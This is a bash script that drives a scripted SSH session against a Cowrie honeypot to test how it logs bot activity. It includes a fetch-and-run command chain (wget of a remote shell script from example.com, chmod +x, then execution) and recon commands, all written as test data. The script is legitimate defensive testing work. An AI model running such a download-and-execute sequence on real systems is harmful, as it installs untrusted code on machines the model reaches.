#!/usr/bin/env bash

# Scripted validation session against the deployed honeypot: what a bot does, with no delay.

# No -e: every failure is handled explicitly below.
set -uo pipefail

DEPENDENCIES=(od tr)
SCRIPT_NAME=$(basename "$0")
REPO=$(cd "$(dirname "$0")/../.." && pwd)
PYTHON="${REPO}/.venv/bin/python"

function usage() {
    cat <<EOM >&2

Runs one val-script session on HOST port 22 with no delay between commands:
echo <random nonce>, uname -a, cat /proc/cpuinfo, wget http://example.com/a.sh, chmod +x a.sh, ./a.sh.
The nonce makes each run's TTY log unique, so Cowrie does not mark a re-run as a duplicate.
Run it only against the AWS honeypot: the wget is blocked there, and nowhere else.

usage: ${SCRIPT_NAME} HOST

exit status: 0 session ran, 1 session failed, 2 usage or dependency error

dependencies: ${DEPENDENCIES[*]} ${PYTHON}

EOM
    exit 2
}

function main() {
    if [ "$#" -ne 1 ] || [ -z "$1" ] || [ "$1" = "-h" ] || [ "$1" = "--help" ]; then
        usage
    fi
    exit_on_missing_tools "${DEPENDENCIES[@]}"
    if [ ! -x "$PYTHON" ]; then
        echo "Error: ${PYTHON} not found; create the repo venv first" >&2
        exit 2
    fi
    local ip
    ip=$(resolve_global_ip "$1") || exit 2
    run_scripted_session "$ip"
}

# The session runs wget, which only the AWS lock-down blocks. A local or private target means a
# Cowrie with no egress block (or someone else's box), so refuse every address that is not global.
# Resolves once and prints the address the session then connects to, so no second lookup can
# return a different (rebound) address.
function resolve_global_ip() {
    "$PYTHON" -I -c '
import ipaddress, socket, sys
addrs = sorted({a[4][0] for a in socket.getaddrinfo(sys.argv[1], 22, proto=socket.IPPROTO_TCP)})
bad = [a for a in addrs if not ipaddress.ip_address(a.split("%")[0]).is_global]
if bad or not addrs:
    sys.exit(f"Error: {sys.argv[1]} resolves to non-global {bad}; run this only against the AWS honeypot")
print(addrs[0])
' "$1"
}

function run_scripted_session() {
    local host="$1"
    local nonce
    nonce=$(od -An -N8 -tx1 /dev/urandom | tr -d ' \n')
    if [ -z "$nonce" ]; then
        echo "Error: could not read a nonce from /dev/urandom" >&2
        exit 1
    fi
    echo "nonce: ${nonce}"
    if ! "$PYTHON" "${REPO}/tests/smoke/session.py" "$host" 22 val-script pw \
        "echo ${nonce}" "uname -a" "cat /proc/cpuinfo" "wget http://example.com/a.sh" "chmod +x a.sh" "./a.sh"; then
        echo "Error: the session failed" >&2
        exit 1
    fi
}

function exit_on_missing_tools() {
    for cmd in "$@"; do
        if command -v "$cmd" &>/dev/null; then
            continue
        fi
        echo "Error: required tool '${cmd}' is not installed or not in PATH" >&2
        exit 2
    done
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    main "$@"
    exit 0
fi
